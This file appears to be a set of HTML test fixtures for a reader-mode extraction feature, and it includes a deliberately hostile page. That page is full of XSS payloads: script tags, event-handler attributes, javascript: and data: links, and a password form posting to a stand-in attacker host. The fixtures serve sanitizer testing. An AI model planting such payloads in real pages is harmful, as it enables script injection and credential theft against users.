/*
 * Copyright: (c) 2024, Alex Kaul
 * GNU General Public License v3.0 or later (see COPYING or https://www.gnu.org/licenses/gpl-3.0.txt)
 */

/** Page snapshots for reader mode specs. */

const paragraph = 'The quick brown fox jumps over the lazy dog, while the readers of this long article keep scrolling, '
  + 'reading, and thinking about foxes, dogs, and the odd habits of both, because good prose needs enough words, '
  + 'commas, and sentences to look like an article to the extraction algorithm.';

export const articleBody = [1, 2, 3, 4, 5].map(i => `<p>Paragraph ${i}. ${paragraph}</p>`).join('\n');

export const pageUrl = 'https://news.example.com/2024/story/index.html';

/** a normal page with chrome around one article */
export const fixtureArticlePage = `<!DOCTYPE html>
<html><head><title>The Fox Story</title></head>
<body>
  <nav><a href="/home">Home</a> <a href="/about">About</a></nav>
  <div id="sidebar"><a href="/ad">Buy stuff</a></div>
  <article>
    <h1>The Fox Story</h1>
    <p class="byline">By Jane Doe</p>
    ${articleBody}
    <p><img src="/img/fox.png" alt="a fox"> <a href="next/page.html">Next page</a>
       <a href="https://other.example.org/x">External</a></p>
  </article>
  <footer>Copyright</footer>
</body></html>`;

/** an article page stuffed with everything that must not survive into the reader view */
export const fixtureHostilePage = `<!DOCTYPE html>
<html><head>
  <title>Hostile</title>
  <base href="https://evil.example.net/">
  <style>body { background: url(javascript:alert('css')) }</style>
  <script>window.__pwned = true; alert('head')</script>
</head>
<body onload="alert('onload')">
  <article>
    <h1>Hostile Article</h1>
    <script>alert('inline script')</script>
    ${articleBody}
    <p onclick="alert('onclick')" onmouseover="alert('hover')">Click-bait paragraph with enough text to be kept, and a few more words for good measure.</p>
    <img src="x" onerror="alert('onerror')" alt="broken">
    <img src="/ok.png" alt="fine">
    <p><a href="javascript:alert('js link')">js link</a> <a href="JaVaScRiPt:alert(1)">mixed case js link</a>
       <a href="data:text/html,<script>alert(1)</script>">data link</a>
       <a href="https://good.example.org/" target="_blank" onclick="steal()">good link</a></p>
    <iframe src="https://evil.example.net/frame"></iframe>
    <object data="x.swf"></object><embed src="x.swf">
    <form action="https://evil.example.net/post"><input name="pw" type="password"><button>Send</button></form>
    <svg onload="alert('svg')"><script>alert('svg script')</script></svg>
    <p style="position:fixed;top:0;left:0;width:100%;height:100%">Overlay attempt paragraph, with a few commas, to look like text.</p>
    <img srcset="https://tracker.example.net/a.png 1x" src="https://tracker.example.net/a.png" alt="">
  </article>
</body></html>`;

/** a page without any article-like text */
export const fixtureNoArticlePage = `<!DOCTYPE html>
<html><head><title>App</title></head>
<body><div id="app"><button>Click me</button><span>Hi</span></div></body></html>`;
